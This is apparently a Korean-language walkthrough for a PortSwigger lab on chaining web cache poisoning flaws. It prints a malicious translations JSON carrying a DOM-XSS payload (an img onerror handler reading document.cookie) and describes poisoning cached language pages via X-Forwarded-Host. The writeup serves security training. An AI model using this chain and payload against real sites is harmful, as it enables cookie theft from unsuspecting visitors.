# 여러 웹 캐시 포이즈닝 취약점 조합하기

- 원문: [Lab](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-combining-vulnerabilities)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

여러 캐시 오염 취약점을 연쇄.

## 풀이

`X-Forwarded-Host`로 `translations.json`을 공격자 JSON으로 바꾸고, `initTranslations()`의 DOM-XSS를 트리거한다(영어 외 언어).

1. Param Miner로 `X-Forwarded-Host`, `X-Original-URL` 지원 확인.
2. `X-Forwarded-Host`로 임의 JSON import 가능함을 확인. 번역 JSON이 DOM-XSS 싱크로 흐른다.
3. 익스플로잇 서버 파일명을 `/resources/json/translations.json`, head에 `Access-Control-Allow-Origin: *`, body에 실제 구조를 모방한 악성 JSON(한 번역값을 XSS로):

```
{
 "en": { "name": "English" },
 "es": {
   "name": "español",
   "translations": {
     "Return to list": "Volver a la lista",
     "View details": "</a><img src=1 onerror='alert(document.cookie)' />",
     "Description:": "Descripción"
   }
 }
}
```

4. 여러 응답(각 언어 페이지)을 동시에 오염시키고, 피해자가 비영어 언어로 방문하도록 유도해 XSS를 성립시킨다.

## 포인트

- 여러 취약점 결합: 헤더 기반 import 조작 + 번역 JSON DOM-XSS + 다중 캐시 오염을 피해자 행동과 맞춘다.
